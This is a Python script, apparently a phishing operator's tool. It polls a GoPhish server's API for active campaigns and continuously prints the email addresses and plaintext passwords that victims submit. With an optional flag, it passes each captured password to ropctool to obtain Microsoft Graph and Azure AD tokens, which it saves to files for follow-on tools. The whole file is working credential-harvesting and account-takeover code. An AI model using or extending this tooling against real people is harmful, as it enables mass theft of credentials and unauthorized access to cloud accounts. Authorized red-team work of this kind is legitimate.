#!/usr/bin/python
import argparse
import json
import os
import ropctool
import requests
import urllib3

from datetime import datetime
from time import sleep
from dotenv import load_dotenv
from tabulate import tabulate

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
SEEN = set()

def process_ropc_result(result, email, password):
    ret = -1
    if not result:
        # empty dict -- this probably means creds failed
        print("[!] No data returned from ropctool -- probably bad credentials or ROPC not allowed.")
        return ret
    else:
        # return codes --
        # graph.windows.net but no graph.microsoft.com -- 1
        # graph.microsoft.com but no graph.windows.net -- 2
        # both -- 3
        print("[+] Successful authentication with ropc! ")
        for scope in result.keys():
            print(f"[+] Scope: {scope}")
            token_dict = result.get(scope)
            for token_type in token_dict.keys():
                token = token_dict.get(token_type)

                # build file name to save token
                username = email.split("@")[0]
                file_name = f"{username}_{token_type}_{datetime.now().strftime('%Y%m%d-%H%M')}.txt"
                with open(file_name, 'w') as outfile:
                    outfile.write(token)
                print(f"[+] Wrote {token_type} to {file_name}")

        # this is kinda dumb, probably a better way to encode the scopes and how they are processed
        if "graph.windows.net" in result.keys() and "graph.microsoft.com" in result.keys():
            # roadrecon + graphrunner case
            ret = 3
        elif "graph.windows.net" in result.keys() and "graph.microsoft.com" not in result.keys():
            # roadrecon case
            ret = 1
        elif "graph.windows.net" not in result.keys() and "graph.microsoft.com" in result.keys():
            # graphrunner case
            ret = 2
        else:
            # neither of these scopes are available - probably shouldn't be here, but fail somehow
            ret = -2

    return ret

def find_active_campaigns(session, api_url, search_term):
    resp = session.get(
        f"{api_url}/api/campaigns/summary"
    )
    resp.raise_for_status()
    return [c for c in resp.json().get("campaigns") if search_term.lower() in c["name"].lower() and c["status"] == "In progress"]

def poll_campaign(session, api_url, campaign_id, do_ropc):
    resp = session.get(f"{api_url}/api/campaigns/{campaign_id}")
    resp.raise_for_status()
    campaign = resp.json()

    timeline = campaign.get("timeline", [])

    new_creds = []
    for event in timeline:
        if event.get("message") != "Submitted Data":
            continue

        email = event.get("email", "unknown")
        timestamp = event.get("time", "")
        key = (campaign_id, email, timestamp)
        if key in SEEN:
            continue
        SEEN.add(key)

        details = json.loads(event.get("details", "{}"))
        payload = details.get("payload", {})
        password = payload.get("password", [""])[0]

        entry = [email, password, timestamp]
        new_creds.append(entry)

        # TODO: fire callback functions/actions when new creds come in.
        # ideas: roadrecon, findmeaccess, graphrunner, o365 login workflow? duo push?
        if do_ropc:
            choice = input(f"[**] Run ropctool? {email} / {password}\t(y/N) ")
            if "y" in choice.lower():
                result = ropctool.run(email, password)
                ret_code = process_ropc_result(result, email, password)

                if ret_code == 1 or ret_code == 3:
                    # roadrecon
                    pass
                if ret_code == 2 or ret_code == 3:
                    # graphrunner
                    pass

    # not using tabulate here so that alignment stays consistent between different campaigns
    for email, password, timestamp in new_creds:
        print(f"{email:<40} {password:<30} {timestamp}")

def main(campaign_name, dotenv_path, do_ropc):
    """
        poll gophish api for more creds related to a particular campaign
        - searches by campaign name to get campaign id(s)
        - searches all events for new passwords coming in

        should fire callback functions/tools for when passwords arrive
    """
    load_dotenv(dotenv_path)
    api_key = os.getenv("GOPHISH_API_KEY")
    api_url = os.getenv("GOPHISH_API_URL")

    session = requests.Session()
    session.verify = False
    session.headers.update({"Authorization": f"Bearer {api_key}"})

    print(f"[*] Searching active campaigns with term: '{campaign_name}'...")
    active_campaigns = find_active_campaigns(session, api_url, campaign_name)
    if not active_campaigns:
        print(f"[-] No active campaigns found matching '{campaign_name}' -- exiting.")
        exit()

    table = [[c["id"], c["name"]] for c in active_campaigns]
    print(tabulate(table, headers=["ID", "Campaign Name"], tablefmt="plain"))
    print()

    choice = input("[**] Please enter the IDs that you want to monitor, space-separated: ")
    campaign_ids = [num for num in choice.split()]
    print(f"[*] You selected: {campaign_ids}")

    while True:
        for campaign_id in campaign_ids:
            poll_campaign(session, api_url, campaign_id, do_ropc)
        sleep(3)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="GoPhish tool")
    parser.add_argument("-c", "--campaign", required=True, help="Campaign name search term")
    parser.add_argument("--ropc", action="store_true", help="Supply this flag to run ropctool when a new credential comes in")
    parser.add_argument("--dotenv-path", required=False, default="/root/bin/.env", help="Path to .env file")
    args = parser.parse_args()
    campaign_name = args.campaign.lower()
    main(campaign_name, args.dotenv_path, args.ropc)
